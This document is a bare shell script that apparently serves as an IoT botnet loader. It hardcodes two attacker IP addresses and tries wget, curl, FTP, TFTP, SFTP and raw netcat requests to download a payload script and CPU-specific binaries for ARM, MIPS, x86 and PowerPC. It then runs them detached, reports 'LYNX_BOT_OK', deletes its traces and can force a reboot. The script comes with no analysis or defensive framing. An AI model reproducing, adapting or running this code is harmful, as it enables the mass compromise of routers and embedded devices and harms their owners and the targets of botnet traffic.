#!/bin/sh

H=${H:-178.128.219.165}
P=${P:-80}
PORTS=${PORTS:-"$P 8081"}
H2=${H2:-103.52.114.138}
HOSTS="$H $H2"

persist_dir=""; best_score=-1
if [ -r /proc/mounts ]; then
  while read dev mnt fstype opts rest; do
    case $fstype in
      ext4) score=10;; ext3) score=9;; ext2) score=8;;
      jffs2) score=7;; ubifs|yaffs2|yaffs) score=6;;
      vfat|fat|exfat) score=5;; *) continue;;
    esac
    case $mnt in
      /data|/etc|/mnt/mtd) score=13;; /cache) score=12;; /mnt) score=11;;
    esac
    if [ -w "$mnt" ] && [ $score -gt $best_score ]; then
      best_score=$score; persist_dir="$mnt"
    fi
  done < /proc/mounts
fi
[ -n "$persist_dir" ] || persist_dir="/tmp"

W=""
for t in "$persist_dir" /tmp /var/tmp /dev/shm /data /cache; do
  [ -d "$t" ] && [ -w "$t" ] || continue
  f=$t/.t$$
  echo '#!/bin/sh' > "$f" 2>/dev/null
  echo 'exit 0' >> "$f" 2>/dev/null
  chmod 755 "$f" 2>/dev/null
  if "$f" 2>/dev/null; then W=$t; rm -f "$f" 2>/dev/null; break; fi
  rm -f "$f" 2>/dev/null
done
[ -n "$W" ] || W=/tmp
cd "$W" || cd /tmp
rm -f .out$$ 2>/dev/null

if [ $# -eq 0 ]; then
  MODE=boot
  JOBS="__payload"
  rm -rf xse.* 2>/dev/null
else
  MODE=work
  TAG=${1:-Telnet}
  m=`uname -m 2>/dev/null`
  case "$m" in
    x86_64|amd64)   L="x86_64 x86" ;;
    i[3-6]86)       L="x86 x86_64" ;;
    aarch64|arm64)  L="aarch64" ;;
    armv7*|armv8l)  L="arm7 arm6 arm5 arm" ;;
    armv6*)         L="arm6 arm5 arm" ;;
    armv5*|armv4*|arm) L="arm5 arm" ;;
    mips)           L="mips mpsl" ;;
    mipsel|mipsle)  L="mpsl" ;;
    ppc|powerpc|ppc64*) L="ppc" ;;
    *)              L="x86_64 x86 aarch64 arm7 arm6 arm5 arm mips mpsl ppc" ;;
  esac
  JOBS="$L"
fi

for a in $JOBS; do
  if [ "$a" = "__payload" ]; then
    o="payload.sh"; rp="/payload.sh"
  else
    o="xse.$a"; rp="/hiddenbin/Space.$a"
  fi
  ok=0
  rm -f "$o" 2>/dev/null

  for hh in $HOSTS; do
    H="$hh"
  for pt in $PORTS; do
    u="http://$H:$pt$rp"
    wget -q -T 20 -O "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
    if [ $ok = 0 ]; then
      busybox wget -q -T 20 -O "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
    fi
    if [ $ok = 0 ]; then
      curl -sk -m 30 -o "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
    fi
    if [ $ok = 0 ]; then
      busybox curl -sk -m 30 -o "$o" "$u" 2>/dev/null && [ -s "$o" ] && ok=1
    fi
    [ $ok = 1 ] && break
  done
  [ $ok = 1 ] && break
  done
  if [ $ok = 0 ] && [ -n "$FTP_USER" ]; then
    busybox ftpget -u "$FTP_USER" -p "$FTP_PASS" "${FTP_HOST:-$H}" "$o" "$rp" >/dev/null 2>&1 &&
      [ -s "$o" ] && ok=1
    if [ $ok = 0 ]; then
      { echo "user $FTP_USER $FTP_PASS"; echo bin; echo "get $rp $o"; echo bye; } |
        ftp -n "${FTP_HOST:-$H}" >/dev/null 2>&1 && [ -s "$o" ] && ok=1
    fi
  fi
  if [ $ok = 0 ]; then
    tftp -g -l "$o" -r "$rp" "${TFTP_HOST:-$H}" >/dev/null 2>&1 && [ -s "$o" ] && ok=1
    if [ $ok = 0 ]; then
      busybox tftp -g -l "$o" -r "$rp" "${TFTP_HOST:-$H}" >/dev/null 2>&1 && [ -s "$o" ] && ok=1
    fi
  fi
  if [ $ok = 0 ] && [ -n "$SFTP_USER" ]; then
    { echo "get $rp $o"; echo bye; } | sftp -b - "${SFTP_USER}@${SFTP_HOST:-$H}" >/dev/null 2>&1 &&
      [ -s "$o" ] && ok=1
  fi
  if [ $ok = 0 ]; then
    for pt in $PORTS; do
      { echo "GET $rp HTTP/1.0"; echo "Host: $H"; echo; } |
        nc -w 15 "$H" "$pt" 2>/dev/null | sed '1,/^\r$/d' > "$o" 2>/dev/null && [ -s "$o" ] && ok=1
      [ $ok = 1 ] && break
    done
  fi

  if [ $ok = 0 ]; then
    rm -f "$o" 2>/dev/null
    if [ "$MODE" = boot ]; then
      exit 0
    fi
    continue
  fi

  if [ "$MODE" = boot ]; then
    chmod 777 payload.sh 2>/dev/null
    sh payload.sh Telnet
    ./payload.sh Telnet
    exit 0
  fi

  sz=`wc -c < "$o" 2>/dev/null | tr -d ' '`
  if [ -z "$sz" ]; then
    for w in $(ls -l "$o" 2>/dev/null); do
      case "$w" in *[!0-9]*) ;; *) [ "$w" -gt "${sz:-0}" ] 2>/dev/null && sz=$w ;; esac
    done
  fi
  if [ -z "$sz" ] || [ "$sz" -lt 20000 ] 2>/dev/null; then
    rm -f "$o" 2>/dev/null
    continue
  fi
  chmod 755 "$o" 2>/dev/null
  bp=""
  if command -v setsid >/dev/null 2>&1; then
    setsid "./$o" $a > .out$$ 2>&1 < /dev/null &
    bp=$!
  elif command -v nohup >/dev/null 2>&1; then
    nohup "./$o" $a > .out$$ 2>&1 < /dev/null &
    bp=$!
  else
    "./$o" $a > .out$$ 2>&1 &
    bp=$!
  fi
  sleep 2
  if [ -s .out$$ ]; then
    rm -f .out$$ 2>/dev/null
    echo LYNX_BOT_OK
    exit 0
  fi
  if [ -n "$bp" ] && kill -0 "$bp" 2>/dev/null; then
    rm -f .out$$ 2>/dev/null
    echo LYNX_BOT_OK
    exit 0
  fi
  rm -f .out$$ "$o" 2>/dev/null
done

rm -rf xse.* .out* payload.sh .t$$ 2>/dev/null
if [ "${REBOOT_OK:-0}" = 1 ]; then
  ${REBOOT_CMD:-reboot -f} 2>/dev/null || reboot -f 2>/dev/null || busybox reboot -f 2>/dev/null
fi
exit 1
